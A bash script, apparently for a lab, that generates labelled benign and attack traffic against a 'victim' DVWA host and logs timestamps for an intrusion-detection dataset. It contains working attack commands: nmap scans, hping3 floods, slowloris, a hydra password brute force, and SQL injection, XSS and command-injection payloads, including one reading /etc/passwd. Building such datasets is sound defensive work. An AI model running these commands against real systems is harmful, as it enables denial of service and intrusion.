#!/usr/bin/env bash
set -u

export VICTIM="${VICTIM:-victim}"
LABELS=/shared/labels.csv
DUR="${DUR:-30}"

mkdir -p /shared
[ -f "$LABELS" ] || echo "scenario,start_epoch,end_epoch" > "$LABELS"
{ printf 'admin\npassword\n123456\nroot\ntest\nletmein\nqwerty\nwelcome\n'; seq 1 2000; } > /tmp/pass.txt

run() {
  local name="$1" dur="$2"; shift 2
  echo ">> $name (max ${dur}s)"
  local s e
  s=$(date +%s.%N)
  timeout "$dur" "$@" >/dev/null 2>&1 || true
  e=$(date +%s.%N)
  echo "$name,$s,$e" >> "$LABELS"
  sleep 5
}

benign_web() {
  while true; do
    curl -s "http://$VICTIM/" >/dev/null
    curl -s "http://$VICTIM/login.php" >/dev/null
    sleep "0.$((RANDOM % 9 + 1))"
  done
}

benign_mqtt() {
  while true; do
    mosquitto_pub -h "$VICTIM" -t sensors/temp -m "$((RANDOM % 40))"
    sleep "0.$((RANDOM % 9 + 1))"
  done
}

web_attacks() {
  while true; do
    curl -s -G "http://$VICTIM/vulnerabilities/sqli/" --data-urlencode "id=1' OR '1'='1" >/dev/null
    curl -s -G "http://$VICTIM/vulnerabilities/xss_r/" --data-urlencode "name=<script>alert(1)</script>" >/dev/null
    curl -s -G "http://$VICTIM/vulnerabilities/exec/" --data-urlencode "ip=127.0.0.1;cat /etc/passwd" >/dev/null
    sleep 0.3
  done
}

export -f benign_web benign_mqtt web_attacks

scenario() {
  case "$1" in
    benign_web)  run benign_web  90 bash -c benign_web ;;
    benign_mqtt) run benign_mqtt 90 bash -c benign_mqtt ;;
    portscan)    run portscan    "$DUR" nmap -sS -p 1-3000 "$VICTIM" ;;
    osscan)      run osscan      "$DUR" nmap -O -sV "$VICTIM" ;;
    syn_flood)   run syn_flood   "$DUR" hping3 -S -p 80 -i u1000 "$VICTIM" ;;
    udp_flood)   run udp_flood   "$DUR" hping3 --udp -p 53 -i u1000 "$VICTIM" ;;
    icmp_flood)  run icmp_flood  "$DUR" hping3 --icmp -i u1000 "$VICTIM" ;;
    slowloris)   run slowloris   "$DUR" slowhttptest -c 300 -H -i 10 -r 50 -t GET -u "http://$VICTIM/" -x 24 -p 3 ;;
    bruteforce)  run bruteforce  "$DUR" hydra -t 4 -l admin -P /tmp/pass.txt "$VICTIM" http-post-form \
                   "/login.php:username=^USER^&password=^PASS^&Login=Login:S=Welcome to Damn Vulnerable Web App" ;;
    web_attacks) run web_attacks 60 bash -c web_attacks ;;
    *) echo "Scénario inconnu : $1"; return 1 ;;
  esac
}

if [ "${1:-all}" = "all" ]; then
  for s in benign_web benign_mqtt portscan osscan syn_flood udp_flood icmp_flood slowloris bruteforce web_attacks; do
    scenario "$s"
  done
else
  scenario "$1"
fi
echo "Terminé. Dates enregistrées dans $LABELS"